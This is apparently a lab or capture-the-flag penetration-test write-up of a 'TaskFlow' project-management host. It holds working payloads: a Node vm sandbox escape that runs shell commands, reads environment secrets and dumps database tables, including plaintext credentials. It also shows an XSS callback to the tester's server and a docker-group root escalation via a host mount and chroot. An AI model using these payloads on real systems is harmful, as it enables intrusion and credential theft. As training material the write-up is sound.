# Objective
You have been hired to perform a penetration test against the client's development infrastructure. The dev team relies heavily on a project management application, which they have provided you access to.

Your task is to start as an unauthenticated attacker, identify all vulnerabilities, and demonstrate full impact by compromising the underlying host (if possible).

The client has provided you with VPN access to their environment, but no other information.

# Enumeration
## Open ports
```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn 10.0.29.166 -vv

Nmap scan report for 10.0.29.166
Host is up, received user-set (0.094s latency).
Scanned at 2026-12-26 17:27:21 GMT for 128s
Not shown: 65533 filtered tcp ports (no-response)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack
80/tcp open  http    syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 127.89 seconds
```

## Nmap
```python
❯❯❯ nmap -p 22,80 -A --min-rate=1000 -sT -Pn 10.0.29.166    
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-26 17:30 +0000
Nmap scan report for 10.0.29.166
Host is up (0.094s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.5 (protocol 2.0)
80/tcp open  http    nginx 1.30.4
|_http-title: Did not follow redirect to http://taskflow.hsm/
|_http-server-header: nginx/1.30.4
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Linux 4.X|5.X (87%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
Aggressive OS guesses: Linux 4.15 - 5.19 (87%)
No exact OS matches for host (test conditions non-ideal).
```

# SSH (22)

```python
❯❯❯ ssh root@taskflow.hsm                 
The authenticity of host 'taskflow.hsm (10.1.218.197)' can't be established.
ED25519 key fingerprint is: SHA256:pkUpeFlkCz0zTebGMpEBNs7mj2hopn3Th92jH45o60g
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:40: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'taskflow.hsm' (ED25519) to the list of known hosts.
root@taskflow.hsm's password: 
```

Password based auth, less secure

# HTTP (80)

![](Pasted%20image%2020261226174126.png)

So in terms of the functionality on the page, there is a login and signup and also a blog

The blogs give some interesting context on the technologies running here

The login page has no overly verbose error messages that reveal valid users

Its also not vulnerable to SQLi

![](Pasted%20image%2020261226175631.png)

Ill create an account and login

![](Pasted%20image%2020261226180809.png)

There is a blog about `image embedding` on the markdown pages, this gave me the idea to try XSS here using the image tags

![](Pasted%20image%2020261226180857.png)

This is confirmed XSS

![](Pasted%20image%2020261226181236.png)

```python
❯❯❯ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.200.105.170 - - [26/Dec/2026 18:12:14] code 404, message File not found
10.200.105.170 - - [26/Dec/2026 18:12:14] "GET /test.txt HTTP/1.1" 404 -
```

I can reach my web server using XSS

![](Pasted%20image%2020261226181443.png)

```python
❯❯❯ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.200.105.170 - - [26/Dec/2026 18:14:25] "GET /sample.png HTTP/1.1" 200 -
```

![](Pasted%20image%2020261226181504.png)

So using a real image and hosting it the same way, i can see it render on the page too

There is also an automations endpoint which stood out to me from the blog explanation

# Remote Code Execution through `/automations`

![](Pasted%20image%2020261226194402.png)

Ill do some research on the vm module and find some POCs, and with the help of AI i can make the modifications to get RCE

> This is a docker container with no connection to anything, so there is no point in trying a reverse shell


```javascript
const error = new Error();
error.name = Symbol();
const f = async () => error.stack;
const promise = f();

promise.catch(e => {
    const Error = e.constructor;
    const Function = Error.constructor;
    const f = new Function(
        "return process.mainModule.require('child_process').execSync('cat /app/src/db.js').toString()"
    );
    console.log(f());
});
```

Ill look at the `db.js` file

```python
✓ Success

--- Logs ---
const { Pool } = require('pg')

const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
})

pool.on('error', (err) => {
  console.error('Unexpected DB pool error:', err.message)
})

module.exports = pool
```

The connection string looks to be a environment variable

Its also using `pool`

> A pool in Node.js is a **cache of reusable database connections** that are borrowed per request and returned afterward, avoiding the cost of opening a new connection each time

# Reading database contents

```javascript
const error = new Error();
error.name = Symbol();
const f = async () => error.stack;
const promise = f();

promise.catch(e => {
    const Error = e.constructor;
    const Function = Error.constructor;
    const f = new Function(
        "return process.mainModule.require('child_process').execSync('env').toString()"
    );
    console.log(f());
});
```

Since i have already established the connection string is stored as an environment variable ill check them all

```python
✓ Success

--- Logs ---
DATABASE_URL=postgresql://taskflow:Pgta5kfl0w_Pr0d!@db:5432/taskflow
NODE_VERSION=20.20.1
HOSTNAME=d045dd66d0b9
YARN_VERSION=1.22.22
SHLVL=2
HOME=/home/sandbox
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
SANDBOX_SECRET=sandbox-shared-secret-change-in-production
PWD=/app
```

```python
DATABASE_URL=postgresql://taskflow:Pgta5kfl0w_Pr0d!@db:5432/taskflow
```

I have found the connection string

```javascript
const error = new Error()
error.name = Symbol()
const f = async () => error.stack
const promise = f()
 
await promise.catch(async (e) => {
  const Error = e.constructor
  const Function = Error.constructor
 
  const getPool = new Function("return process.mainModule.require('/app/src/db.js')")
 
  const pool = getPool()
  const result = await pool.query("SELECT datname FROM pg_database;")
 
  log(JSON.stringify(result.rows))
})
```

Now using what i know of the connection string and the database pools i can craft a new payload with the help of AI

```python
✓ Success

--- Logs ---
[{"datname":"postgres"},{"datname":"taskflow"},{"datname":"template1"},{"datname":"template0"}]
```

Ill dump the database names

```javascript
const error = new Error()
error.name = Symbol()
const f = async () => error.stack
const promise = f()
 
await promise.catch(async (e) => {
  const Error = e.constructor
  const Function = Error.constructor
 
  const getPool = new Function("return process.mainModule.require('/app/src/db.js')")
 
  const pool = getPool()
  const result = await pool.query("SELECT table_name FROM information_schema.tables WHERE table_schema = 'public'")
 
  log(JSON.stringify(result.rows)) // make output a little nicer
})
```

```python
✓ Success

--- Logs ---
[{"table_name":"users"},{"table_name":"tasks"},{"table_name":"comments"},{"table_name":"automations"},{"table_name":"pages"},{"table_name":"images"}]
```

These are the table names, ill start with `comments`

```javascript
const error = new Error()
error.name = Symbol()
const f = async () => error.stack
const promise = f()
 
await promise.catch(async (e) => {
  const Error = e.constructor
  const Function = Error.constructor
 
  const getPool = new Function("return process.mainModule.require('/app/src/db.js')")
 
  const pool = getPool()
  const result = await pool.query("SELECT * FROM comments")
 
  log(JSON.stringify(result.rows)) // make output a little nicer
})
```

```python
✓ Success

--- Logs ---
[{"id":1,"task_id":4,"user_id":1,"content":"Randy confirmed he can start next week. Need to get his access sorted before Monday.","created_at":"2026-03-24T19:06:44.132Z"},{"id":2,"task_id":4,"user_id":1,"content":"Created the account on gitea.taskflow.hsm:\n\nUsername: randy\nPassword: R4ndyFr33worK!2025\n\nHe should change this on first login but knowing Randy he probably won't.","created_at":"2026-03-24T19:06:44.147Z"},{"id":3,"task_id":4,"user_id":1,"content":"SSH key upload is enabled so he can push via git+ssh once he adds his public key.","created_at":"2026-03-24T19:06:44.151Z"},{"id":4,"task_id":4,"user_id":1,"content":"Done. Sent Randy the credentials via encrypted email.","created_at":"2026-03-24T19:06:44.156Z"},{"id":5,"task_id":1,"user_id":1,"content":"Pipeline is green. E2E tests run on every push to main. Deploys automatically if tests pass.","created_at":"2026-03-24T19:06:44.164Z"},{"id":6,"task_id":11,"user_id":7,"content":"I feel so many things at the same time","create
```

```python
randy:R4ndyFr33worK!2025
```

These creds are apparantly for the gitea instance

# Reverse shell

![](Pasted%20image%2020261226202632.png)

Using the discovered creds from the database i can log in as randy

![](Pasted%20image%2020261226210618.png)

I can place a reverse shell in this spot, the other highlighted function always fails so ill remove it

![](Pasted%20image%2020261226210737.png)

I now have a reverse shell!

# Access as root

```python
┌─[echoes@TaskFlow]──[~]
└─▶ id
uid=1000(echoes) gid=1000(echoes) groups=1000(echoes),970(docker),998(wheel)
```

My user is part of the `docker` group

```python
docker images
                                                                                          i Info →   U  In Use
IMAGE                                                       ID             DISK USAGE   CONTENT SIZE   EXTRA
bitnami/git:latest                                          e1d8c8b3fe0d       1.26GB          347MB        
ghcr.io/actions/test-ubuntu-git:main.20240221.114913.703z   c596ff4dc901        308MB         88.2MB        
node:20-alpine                                              b88333c42c23        194MB         48.7MB        
oven/bun:1-alpine                                           7ed9f74c326d        153MB         44.8MB    U   
postgres:16-alpine                                          20edbde7749f        395MB          111MB    U   
taskflow-sandbox:latest                                     6b611c6db80b        209MB         50.3MB    U   
ubuntu/squid:latest                                         6a097f68bae7        303MB         70.3MB   
```

Ill list the docker images

```python
┌─[echoes@TaskFlow]──[/]
└─▶ docker run -v /:/mnt -it node:20-alpine chroot /mnt sh
sh-5.3# whoami
root
sh-5.3# 
```

I now have access as root

```python
sh-5.3# ls -la
total 32
drwxr-x---  6 root root 4096 Sep 10 20:45 .
dr-xr-xr-x 17 root root 4096 Sep 27 14:19 ..
lrwxrwxrwx  1 root root    9 Mar 26  2026 .bash_history -> /dev/null
drwxr-xr-x  3 root root 4096 Mar 26  2026 .bun
drwx------  3 root root 4096 Sep 10 18:51 .cache
drwx------  3 root root 4096 Mar 24  2026 .gnupg
lrwxrwxrwx  1 root root    9 Mar 26  2026 .lesshst -> /dev/null
lrwxrwxrwx  1 root root    9 Mar 26  2026 .python_history -> /dev/null
drwx------  2 root root 4096 Mar 24  2026 .ssh
-rw-rw-rw-  1 root root 3073 Sep 10 20:45 .viminfo
-r--------  1 root root   38 Sep 10 20:57 root.txt
sh-5.3# cat root.txt
```

Now i have full access to the root directory





